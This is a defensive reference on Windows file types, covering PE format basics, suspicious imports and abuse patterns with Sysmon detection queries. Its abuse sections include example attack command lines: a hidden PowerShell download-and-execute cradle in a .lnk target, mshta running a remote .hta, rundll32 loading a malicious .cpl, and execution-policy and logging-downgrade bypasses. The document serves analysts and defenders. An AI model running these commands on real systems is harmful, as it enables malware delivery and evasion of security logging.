# Windows File Types Reference

**Scope:** File types reference. No exploit or payload code is included.

---

## Fundamentals
The Portable Executable (PE) format is the standard data structure that encapsulates information necessary for the Windows OS loader to manage the wrapped executable code. Windows executables share this common structure because it provides a consistent, standardized way for the operating system to map a file into memory, resolve dependencies, and execute it regardless of whether it is a `.exe`, `.dll`, or `.sys` file.

## 1. PE Format Basics

The **Portable Executable (PE)** format is the standard binary format for Windows executables and libraries. The following file types are all PE binaries:

| Extension | Common role |
|-----------|-------------|
| `.exe` | Executable |
| `.dll` | Dynamic-link library |
| `.sys` | Kernel-mode driver |
| `.scr` | Screen saver (structurally identical to .exe) |
| `.ocx` | ActiveX control (COM in-process server) |
| `.cpl` | Control Panel applet (structurally a DLL) |
| `.drv` | Legacy device driver |

### Magic bytes

A PE file begins with a **DOS stub header**. The first two bytes are `4D 5A` — the ASCII characters `MZ` (initials of Mark Zbikowski, one of the format's designers). This is the definitive signature of a PE file, independent of extension.

- Offset `0x00` — `4D 5A` (`MZ`) — DOS stub magic
- Offset `0x3C` — 4-byte DWORD — offset of the PE signature within the file
- At that offset — `50 45 00 00` (`PE\x00\x00`) — PE signature

The DOS stub itself is a small MS-DOS program that prints "This program cannot be run in DOS mode" if executed under DOS. Its presence at the start of every PE file is what produces the `MZ` magic.

Verifying magic bytes:

```powershell
# Read first 2 bytes of a suspect file
$bytes = [System.IO.File]::ReadAllBytes("C:\suspect\file.scr") | Select-Object -First 2
$bytes | ForEach-Object { $_.ToString("X2") }
# Expected for any PE: 4D 5A
```

```powershell
# CyberChef: input file -> 'To Hex' operation on first 4 bytes
# PEStudio: opens any PE and displays header fields, magic, section table
```

**Why this matters:** File extensions are trivially renamed. An attacker delivering `invoice.pdf.scr` or simply `document.scr` relies on the victim (or a mail filter) treating the extension as authoritative. The magic bytes identify the true file type regardless of extension. Any analysis pipeline that relies solely on extension is incomplete.

### Key PE sections

| Section | Contents | Analyst relevance |
|---------|----------|-------------------|
| `.text` | Compiled executable code | Primary code region; disassembly target |
| `.data` | Initialized read-write data (globals) | May contain embedded configuration, strings |
| `.rdata` | Read-only data — imports, exports, string literals | IAT lives here; inspect for suspicious imports |
| `.rsrc` | Resources: icons, manifests, version info, embedded files | Malware embeds payloads here; version info may be spoofed or absent |
| `.reloc` | Base relocation table | Used when the binary cannot load at its preferred base address |

Section names are advisory, not enforced. Packers and obfuscators routinely use non-standard or randomized section names (e.g., `.upx0`, `.ndata`, random strings). The absence of expected sections or the presence of a single executable section with high entropy is an indicator of packing.

### Import Address Table (IAT)

The IAT records every external DLL and function a binary imports at load time. It is the primary static indicator of a binary's behavioral profile.

Imports warranting closer inspection when present without apparent legitimate purpose:

| Import | Capability |
|--------|-----------|
| `VirtualAllocEx` | Allocates memory in a remote process |
| `WriteProcessMemory` | Writes data into a remote process |
| `CreateRemoteThread` | Creates a thread in a remote process |
| `NtCreateThreadEx` | Lower-level remote thread creation |
| `QueueUserAPC` | Queues an APC to a thread in another process |
| `SetWindowsHookEx` | Installs a system-wide message hook |
| `ReadProcessMemory` | Reads memory from a remote process |
| `LoadLibraryA` / `LoadLibraryW` | Loads a DLL by name |
| `GetProcAddress` | Resolves a function address at runtime (common in dynamic API resolution) |
| `WinExec`, `ShellExecuteA` | Executes a command or file |
| `URLDownloadToFileA` | Downloads a URL to disk |
| `InternetOpenA`, `HttpOpenRequestA` | Raw WinInet HTTP calls |

A heavily obfuscated binary may import very few functions — sometimes only `LoadLibraryA` and `GetProcAddress` — and resolve everything else dynamically. A nearly empty IAT in a binary claiming to have rich functionality is itself a red flag.

### Export table

Present in DLLs and occasionally in EXEs. Lists functions that the binary makes available to callers, identified by **name** and/or **ordinal** (integer index). A DLL exporting by ordinal only (no named exports) is harder to analyze statically. Inspect exports in PEStudio or with `dumpbin /exports` (Windows SDK) or `objdump -x` (Binutils).

---

## 2. Extension Reference Table

| Extension | Structural type | PE binary | Notes |
|-----------|----------------|-----------|-------|
| `.exe` | Portable Executable | Yes | Standard Windows application executable. Loaded directly by the OS loader or via `CreateProcess`. |
| `.dll` | Portable Executable (DLL flag set in PE header) | Yes | Loaded into the address space of a host process. Cannot be run directly without a loader such as `rundll32.exe`. |
| `.sys` | Portable Executable | Yes | Kernel-mode driver. Loaded by the Service Control Manager or kernel. Runs in Ring 0; bypasses most user-mode security controls. |
| `.scr` | Portable Executable | Yes | Windows Screen Saver. Structurally identical to `.exe`. Registered as a safe file type in some contexts; historically excluded from attachment scanning in older mail clients. |
| `.cpl` | Portable Executable (DLL) | Yes | Control Panel applet. A DLL implementing the `CPlApplet` export. Can be executed via `rundll32.exe shell32.dll,Control_RunDLL file.cpl` or by double-click. |
| `.ocx` | Portable Executable (DLL) | Yes | ActiveX/OLE control. COM in-process server registered under `HKCR\CLSID`. Historically abused via Internet Explorer and Office documents. |
| `.lnk` | Shell Link Binary format | No | Windows Shortcut. Not a PE. Binary format documenting a link target, arguments, working directory, icon, and shell metadata. Contains forensic artifacts (volume serial number, MAC address of creating host). |
| `.ps1` | Plain text | No | PowerShell script. Interpreted by `powershell.exe` or `pwsh.exe`. Execution governed by the `ExecutionPolicy` setting. May be Base64-encoded or obfuscated. |
| `.bat` | Plain text | No | Windows batch script. Interpreted by `cmd.exe`. No compilation; commands execute sequentially. Commonly used as a first-stage dropper or persistence mechanism. |
| `.vbs` | Plain text | No | VBScript source. Interpreted by `wscript.exe` (windowed) or `cscript.exe` (console). Access to COM objects including `WScript.Shell`, `XMLHTTP`, and the file system. Often obfuscated. |
| `.hta` | Plain text (HTML + script) | No | HTML Application. Executed by `mshta.exe`. Runs VBScript or JScript outside the browser sandbox, with full user-mode COM access. Can reference remote URLs as its source. |

---

## 3. Abuse Patterns

### .scr masquerading — T1036 (Masquerading)

`.scr` files are PE executables. The Windows shell treats them identically to `.exe` files for execution purposes. They are registered as safe for execution when double-clicked.

Delivery vectors:
- Email attachment: a file named `Q3_Report.pdf.scr` or `ScreenSaver.scr` where the PDF icon is set in the PE's resource section.
- Dropped to disk by a first-stage loader.

Detection:
- Verify magic bytes — `MZ` at offset 0 confirms PE, regardless of extension.
- AV/EDR telemetry: execution of a `.scr` file from a user's download directory, temp folder, or email client staging directory.
- Sysmon Event ID 1 (Process Create): `Image` field ending in `.scr` from an unexpected path.

```powershell
# Sysmon Event ID 1 — flag .scr executions outside Windows directory
# Filter: Image like '%.scr' AND NOT Image like 'C:\Windows\%'
```

---

### .cpl via rundll32 — T1218.002 (Signed Binary Proxy Execution: Control Panel)

`.cpl` files are DLLs. They implement the `CPlApplet` exported function. Execution does not require the binary to be registered in the Control Panel; `rundll32.exe` can load them directly.

```
rundll32.exe shell32.dll,Control_RunDLL C:\path\to\malicious.cpl
```

A double-click on a `.cpl` file invokes the same code path through the shell. Attackers deliver `.cpl` files because:
- Some mail gateways and proxies do not block `.cpl` extensions.
- Extension-based filtering that blocks `.dll` may not block `.cpl`.
- Execution appears under the signed `rundll32.exe` process, which is a common LOLBin.

Detection:
- Sysmon Event ID 1: `rundll32.exe` with command-line arguments referencing `Control_RunDLL` and an unusual path.
- Sysmon Event ID 7 (ImageLoad): a `.cpl` file loaded as an image from a non-system path.
- Network connections from `rundll32.exe` — `rundll32` should not initiate outbound connections in most environments.

```powershell
# Detection query concept (Sysmon + Event ID 1)
# CommandLine: *Control_RunDLL* AND NOT (CommandLine: *\Windows\System32\* OR CommandLine: *\Windows\SysWOW64\*)
```

---

### .lnk payloads — T1547.009 / T1566.001

`.lnk` files are **not** PE binaries. They use the **Shell Link Binary** format (documented in MS-SHLLINK). The format contains:
- Link target path (the actual executable being launched)
- Command-line arguments passed to the target
- Working directory
- Icon resource location (allows spoofing a document appearance)
- Shell metadata blocks

**Abuse:** A `.lnk` file can specify any executable as its target, including:

```
Target: C:\Windows\System32\powershell.exe
Arguments: -WindowStyle Hidden -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('http://[redacted]/payload')"
```

The shortcut icon is set to a Word or PDF icon. The filename is `Invoice_August.pdf.lnk`. Many mail clients and file explorers hide the `.lnk` extension.

**Forensic value of .lnk metadata:** The Shell Link binary format records:
- Volume serial number of the drive the target resided on when the shortcut was created
- NetBIOS name of the host that created the shortcut
- MAC address of the creating host's primary network adapter (stored in a GUID within the file)

This information persists in `.lnk` files distributed in phishing campaigns and can be used to attribute the infrastructure used to generate them.

Detection:
- Sysmon Event ID 1: `powershell.exe` or `cmd.exe` spawned with parent `explorer.exe`, with arguments indicative of a download cradle.
- File creation telemetry: `.lnk` files created in `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\` (persistence) or in user temp/download directories (delivery).
- Parse `.lnk` files with `LECmd` (Eric Zimmermann's tool) to extract metadata including host information from the binary format.

---

### .hta via mshta — T1218.005 (Signed Binary Proxy Execution: Mshta)

`.hta` (HTML Application) files are executed by `mshta.exe`, a signed Windows binary. `mshta.exe` hosts an IE-compatible HTML rendering engine and a full scripting runtime (VBScript, JScript), but **without the browser's security sandbox**.

Capabilities available to a `.hta`:
- Full COM object instantiation
- File system read/write via `Scripting.FileSystemObject`
- Shell execution via `WScript.Shell`
- Network access via `MSXML2.XMLHTTP` or `WinHttp.WinHttpRequest`
- No Protected Mode or zone restrictions

`mshta.exe` can execute a `.hta` from a remote URL:

```
mshta.exe http://[redacted]/payload.hta
```

This means no file need touch disk until the script itself chooses to write one.

Detection:
- Sysmon Event ID 1: `mshta.exe` with a remote URL in its command line, or spawning child processes (`cmd.exe`, `powershell.exe`, `wscript.exe`).
- Network telemetry: `mshta.exe` initiating HTTP/HTTPS connections — abnormal in most environments.
- `.hta` file creation in temp directories followed immediately by `mshta.exe` execution.
- Office application spawning `mshta.exe` as a child process — a strong indicator of macro-based delivery.

```powershell
# Sysmon Event ID 1 detection concept
# Image: *\mshta.exe AND (CommandLine: *http* OR ParentImage: *\winword.exe OR ParentImage: *\excel.exe)
```

---

### .ps1 execution policy bypass

PowerShell's `ExecutionPolicy` is a preference setting, not a security boundary. It governs which scripts can run based on their signature status. It does not prevent execution of script content delivered by other means.

Common bypass techniques:

```powershell
# Bypass flag — sets policy to Unrestricted for the invocation
powershell.exe -ExecutionPolicy Bypass -File payload.ps1

# EncodedCommand — Base64-encodes the script; bypasses policy check on file-based execution
powershell.exe -EncodedCommand <base64>

# Stdin pipe — policy check applies to files, not stdin
Get-Content payload.ps1 | powershell.exe -

# Downgrade attack — version 2 had weaker logging
powershell.exe -Version 2 -Command "..."
```

Detection:
- **Script Block Logging** (enabled via Group Policy or registry): captures the decoded content of every script block executed, including dynamically composed and deobfuscated code. Event ID `4104` in the `Microsoft-Windows-PowerShell/Operational` log.
- **Module Logging** (Event ID `4103`): logs pipeline input/output and parameter binding.
- **AMSI (Antimalware Scan Interface):** PowerShell submits script content to registered AV/EDR providers before execution. A bypass attempt targeting AMSI (patching `amsi.dll` in memory) may itself be visible in process memory or via ETW traces.
- Sysmon Event ID 1: `powershell.exe` with `-EncodedCommand`, `-ExecutionPolicy Bypass`, `-WindowStyle Hidden`, or `-NonInteractive` flags — especially when spawned by Office applications, `explorer.exe`, or other unusual parents.
- Version 2 downgrade: `powershell.exe -Version 2` — PowerShell v2 predates Script Block Logging; its invocation in a modern environment warrants investigation.

---

## Further Reading
* [PE Format (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
* [MITRE ATT&CK: Masquerading (T1036)](https://attack.mitre.org/techniques/T1036/)
